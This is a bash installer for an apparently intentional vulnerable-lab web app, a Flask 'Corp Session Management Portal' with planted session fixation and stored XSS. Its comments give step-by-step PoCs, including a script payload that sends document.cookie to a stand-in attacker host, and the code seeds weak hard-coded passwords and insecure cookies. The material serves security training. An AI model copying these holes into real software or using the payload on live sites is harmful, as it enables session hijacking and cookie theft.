#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Internal Session Management Portal
# Set      : Memcached Set
# Port     : 3000
# Service  : session-portal.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Session Fixation
#     Endpoint : GET /auth/login?session_id=<value>
#     Vector   : The login endpoint accepts a 'session_id' parameter and,
#                if provided, uses it as the authenticated session token
#                instead of generating a new one. An attacker can pre-set a
#                known session ID, send the crafted login URL to a victim,
#                wait for the victim to log in, then use the same session ID
#                to hijack the authenticated session.
#     PoC:
#       1. Attacker picks a session ID: ATTACKER_SESSION_123
#       2. Sends victim: http://target:3000/auth/login?session_id=ATTACKER_SESSION_123
#       3. Victim logs in — server maps ATTACKER_SESSION_123 to victim's account
#       4. Attacker accesses /dashboard with Cookie: session=ATTACKER_SESSION_123
#       5. Attacker is now authenticated as victim without their credentials
#
#   [Client-Side] Stored XSS
#     Endpoint : POST /profile/update  →  GET /admin/users
#     Vector   : The 'display_name' field is stored to SQLite and rendered
#                via Markup(), bypassing Jinja2 auto-escaping. Executes in
#                every admin session viewing the user management panel.
#     PoC      : display_name = <script>fetch('http://attacker/?c='+document.cookie)</script>
# =============================================================================

set -euo pipefail

APP_NAME="session-portal"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask 

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Internal Session Management Portal — Corp SSO & Access Control Panel"""

import os, sqlite3, uuid, hashlib
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g, make_response)
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'sessions.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE, password_hash TEXT,
        display_name TEXT, role TEXT,
        active INTEGER DEFAULT 1,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS sessions (
        session_id TEXT PRIMARY KEY,
        user_id INTEGER, username TEXT, role TEXT,
        ip TEXT, created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        last_seen DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS audit_log (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT, action TEXT, detail TEXT,
        ip TEXT, ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM users').fetchone()[0] == 0:
        def mkhash(p): return hashlib.sha256(p.encode()).hexdigest()
        c.executemany('INSERT INTO users(username,password_hash,display_name,role) VALUES(?,?,?,?)', [
            ('admin',      mkhash('admin123'),    'Administrator',       'admin'),
            ('jmitchell',  mkhash('Password1!'),  'James Mitchell',      'user'),
            ('tbradley',   mkhash('Security1!'),  'Tom Bradley',         'security'),
            ('svc_monitor',mkhash('M0nitor99'),   'Monitoring Service',  'service'),
        ])
    c.commit(); c.close()

ACC = '#0f766e'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Session Portal | Corp SSO</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#071a1a;color:#e2e8f0;min-height:100vh}
.top{background:#0d2b2b;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #0f766e}
.top h1{font-size:17px;color:#2dd4bf;letter-spacing:1px}
.top span{font-size:12px;color:#4a6a68}
nav{background:#0d2b2b;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #1a4545}
nav a{color:#5eead4;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#0f766e;color:#fff}
.wrap{padding:22px;max-width:900px;margin:0 auto}
.card{background:#0d2b2b;border:1px solid #1a4545;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#2dd4bf;margin-bottom:11px;border-bottom:1px solid #1a4545;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#071a1a;padding:7px 9px;text-align:left;color:#5eead4}
td{padding:6px 9px;border-bottom:1px solid #1a4545;vertical-align:top}
tr:hover td{background:#071a1a}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.admin{background:#450a0a;color:#fca5a5}.user{background:#134e4a;color:#6ee7b7}
.svc{background:#1e3a5f;color:#93c5fd}.sec{background:#3b1f5e;color:#c4b5fd}
input{background:#071a1a;color:#e2e8f0;border:1px solid #1a4545;
  padding:9px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#0f766e;color:#fff;border:none;padding:9px 20px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:10px;width:100%}
label{font-size:12px;color:#5eead4;display:block;margin-top:10px}
.info{font-size:12px;color:#5eead4;background:#071a1a;padding:8px 10px;
      border-radius:3px;border:1px solid #1a4545;margin-bottom:10px}
.err{font-size:12px;color:#fca5a5;background:#2d0a0a;padding:8px 10px;
     border-radius:3px;border:1px solid #7f1d1d;margin-bottom:10px}
a{color:#0f766e}
.footer{text-align:center;padding:14px;color:#1a4545;font-size:11px;
        border-top:1px solid #1a4545;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9632; Corp Session Management Portal</h1>
<span>Single Sign-On &bull; Access Control &bull; Internal</span></div>
<nav>
  <a href="/">Home</a>
  <a href="/auth/login">Login</a>
  <a href="/dashboard">Dashboard</a>
  <a href="/admin/users">User Management</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Session Portal &mdash; Corp SSO &mdash; Internal Use Only</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

def get_session(req):
    sid = req.cookies.get('session')
    if not sid: return None
    return get_db().execute(
        'SELECT * FROM sessions WHERE session_id=?', (sid,)
    ).fetchone()

def role_badge(r):
    return f'<span class="b {r}">{r}</span>'

@app.route('/')
def index():
    sess = get_session(request)
    if sess:
        body = f'''<div class="card">
        <h2>Welcome, {sess["username"]}</h2>
        <p style="font-size:13px;color:#5eead4;margin-bottom:10px">
          You are logged in as <strong>{sess["username"]}</strong>
          ({role_badge(sess["role"])}).
        </p>
        <p style="font-size:13px"><a href="/dashboard">Go to Dashboard</a>
        &nbsp;&nbsp;<a href="/auth/logout">Logout</a></p>
        </div>'''
    else:
        body = '''<div class="card">
        <h2>Corp Single Sign-On</h2>
        <p style="font-size:13px;color:#5eead4;margin-bottom:12px">
          Please <a href="/auth/login">sign in</a> to access internal systems.
        </p></div>'''
    return render(body)

@app.route('/auth/login', methods=['GET', 'POST'])
def login():
    # ----------------------------------------------------------------
    # VULNERABILITY: Session Fixation
    # If a 'session_id' parameter is present in the GET request, it is
    # accepted as the new session token rather than generating a fresh one.
    # An attacker who pre-chooses a session ID and sends the crafted URL
    # to a victim can, after the victim authenticates, use the same ID to
    # hijack their authenticated session.
    #
    # Normal flow: server generates random UUID → sets cookie
    # Vulnerable flow:
    #   1. Attacker visits: /auth/login?session_id=ATTACKER_CHOSEN_ID
    #   2. Sends URL to victim
    #   3. Victim enters credentials and logs in successfully
    #   4. Server stores ATTACKER_CHOSEN_ID as the authenticated session
    #   5. Attacker uses Cookie: session=ATTACKER_CHOSEN_ID → logged in as victim
    #
    # No regeneration of session ID on successful authentication.
    # ----------------------------------------------------------------
    fixed_sid = request.args.get('session_id', '')
    error     = ''
    info      = ''

    if fixed_sid:
        info = f'Session ID pre-set: {fixed_sid[:32]}... (session fixation surface)'

    if request.method == 'POST':
        username  = request.form.get('username', '').strip()
        password  = request.form.get('password', '').strip()
        post_sid  = request.form.get('fixed_session_id', '').strip()

        pw_hash = hashlib.sha256(password.encode()).hexdigest()
        db      = get_db()
        user    = db.execute(
            'SELECT * FROM users WHERE username=? AND password_hash=? AND active=1',
            (username, pw_hash)
        ).fetchone()

        if user:
            # Use the attacker-supplied session ID if present, else generate new
            sid = post_sid if post_sid else str(uuid.uuid4())

            db.execute('DELETE FROM sessions WHERE user_id=? AND session_id!=?',
                       (user['id'], sid))
            db.execute(
                'INSERT OR REPLACE INTO sessions(session_id,user_id,username,role,ip) VALUES(?,?,?,?,?)',
                (sid, user['id'], user['username'], user['role'],
                 request.remote_addr)
            )
            db.execute('INSERT INTO audit_log(username,action,detail,ip) VALUES(?,?,?,?)',
                       (username, 'LOGIN', f'session={sid[:16]}...', request.remote_addr))
            db.commit()

            resp = make_response(redirect(url_for('dashboard')))
            resp.set_cookie('session', sid, httponly=False,
                            samesite=None)  # No SameSite, no Secure, no HttpOnly
            return resp
        else:
            error = 'Invalid username or password.'

    info_html = f'<div class="info">{info}</div>' if info else ''
    err_html  = f'<div class="err">{error}</div>' if error else ''

    body = f'''<div class="card">
    <h2>Sign In</h2>
    {info_html}{err_html}
    <form method="POST" action="/auth/login">
      <input type="hidden" name="fixed_session_id" value="{fixed_sid}">
      <label>Username</label>
      <input type="text" name="username" placeholder="corp.local username" required autocomplete="off">
      <label>Password</label>
      <input type="password" name="password" placeholder="Password" required>
      <button type="submit">Sign In</button>
    </form>
    <p style="font-size:11px;color:#1a4545;margin-top:10px">
      Corp SSO &bull; Contact IT for access issues
    </p>
    </div>'''
    return render(body)

@app.route('/auth/logout')
def logout():
    sid = request.cookies.get('session')
    if sid:
        get_db().execute('DELETE FROM sessions WHERE session_id=?', (sid,))
        get_db().commit()
    resp = make_response(redirect(url_for('index')))
    resp.delete_cookie('session')
    return resp

@app.route('/dashboard')
def dashboard():
    sess = get_session(request)
    if not sess:
        return redirect(url_for('login'))
    logs = get_db().execute('SELECT * FROM audit_log ORDER BY id DESC LIMIT 8').fetchall()
    log_rows = ''.join(
        f'<tr><td>{l["username"]}</td><td>{l["action"]}</td>'
        f'<td>{l["detail"]}</td><td>{l["ts"][:16]}</td></tr>'
        for l in logs
    )
    body = f'''<div class="card">
    <h2>Dashboard — {sess["username"]}</h2>
    <table>
      <tr><td width="130"><b>Username</b></td><td>{sess["username"]}</td></tr>
      <tr><td><b>Role</b></td><td>{role_badge(sess["role"])}</td></tr>
      <tr><td><b>Session ID</b></td>
          <td style="font-family:monospace;font-size:11px">{sess["session_id"]}</td></tr>
      <tr><td><b>IP</b></td><td>{sess["ip"]}</td></tr>
      <tr><td><b>Last Seen</b></td><td>{sess["last_seen"]}</td></tr>
    </table></div>
    <div class="card"><h2>Audit Log</h2>
    <table><tr><th>User</th><th>Action</th><th>Detail</th><th>Time</th></tr>
    {log_rows}</table></div>'''
    return render(body)

@app.route('/profile/update', methods=['POST'])
def update_profile():
    sess = get_session(request)
    if not sess: return redirect(url_for('login'))
    display_name = request.form.get('display_name', '').strip()
    if display_name:
        db = get_db()
        db.execute('UPDATE users SET display_name=? WHERE username=?',
                   (display_name, sess['username']))
        db.execute('INSERT INTO audit_log(username,action,detail,ip) VALUES(?,?,?,?)',
                   (sess['username'], 'PROFILE_UPDATE',
                    f'display_name={display_name[:30]}', request.remote_addr))
        db.commit()
    return redirect(url_for('dashboard'))

@app.route('/admin/users')
def admin_users():
    sess = get_session(request)
    if not sess or sess['role'] != 'admin':
        return redirect(url_for('login'))
    users = get_db().execute('SELECT * FROM users ORDER BY id').fetchall()

    # ----------------------------------------------------------------
    # VULNERABILITY: Stored XSS
    # display_name is stored raw and rendered via Markup().
    # Executes in the admin session viewing this panel.
    # PoC (via /profile/update while logged in):
    #   display_name = <script>fetch('http://attacker/?c='+document.cookie)</script>
    # Impact: admin session cookie theft → full account takeover
    # ----------------------------------------------------------------
    rows = ''.join(
        f'<tr><td>{u["id"]}</td>'
        f'<td>{u["username"]}</td>'
        f'<td>{Markup(u["display_name"])}</td>'
        f'<td>{role_badge(u["role"])}</td>'
        f'<td>{"&#10003;" if u["active"] else "&#10007;"}</td></tr>'
        for u in users
    )
    body = f'''<div class="card">
    <h2>User Management ({len(users)} accounts)</h2>
    <table><tr><th>ID</th><th>Username</th><th>Display Name</th>
    <th>Role</th><th>Active</th></tr>{rows}</table></div>
    <div class="card"><h2>Update Your Display Name</h2>
    <form method="POST" action="/profile/update">
      <label>Display Name</label>
      <input type="text" name="display_name" placeholder="Your display name">
      <button type="submit" style="width:auto;padding:7px 16px">Update</button>
    </form></div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os,hashlib,uuid
DB='/opt/session-portal/data/sessions.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY AUTOINCREMENT,
username TEXT UNIQUE,password_hash TEXT,display_name TEXT,role TEXT,
active INTEGER DEFAULT 1,ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
c.execute('''CREATE TABLE IF NOT EXISTS sessions(session_id TEXT PRIMARY KEY,
user_id INTEGER,username TEXT,role TEXT,ip TEXT,
created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
last_seen DATETIME DEFAULT CURRENT_TIMESTAMP)''')
c.execute('''CREATE TABLE IF NOT EXISTS audit_log(id INTEGER PRIMARY KEY AUTOINCREMENT,
username TEXT,action TEXT,detail TEXT,ip TEXT,
ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
def mkhash(p): return hashlib.sha256(p.encode()).hexdigest()
if c.execute('SELECT COUNT(*) FROM users').fetchone()[0]==0:
    c.executemany('INSERT INTO users(username,password_hash,display_name,role) VALUES(?,?,?,?)',[
        ('admin',mkhash('admin123'),'Administrator','admin'),
        ('jmitchell',mkhash('Password1!'),'James Mitchell','user'),
        ('tbradley',mkhash('Security1!'),'Tom Bradley','security'),
        ('svc_monitor',mkhash('M0nitor99'),'Monitoring Service','service')])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Internal Session Management Portal
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
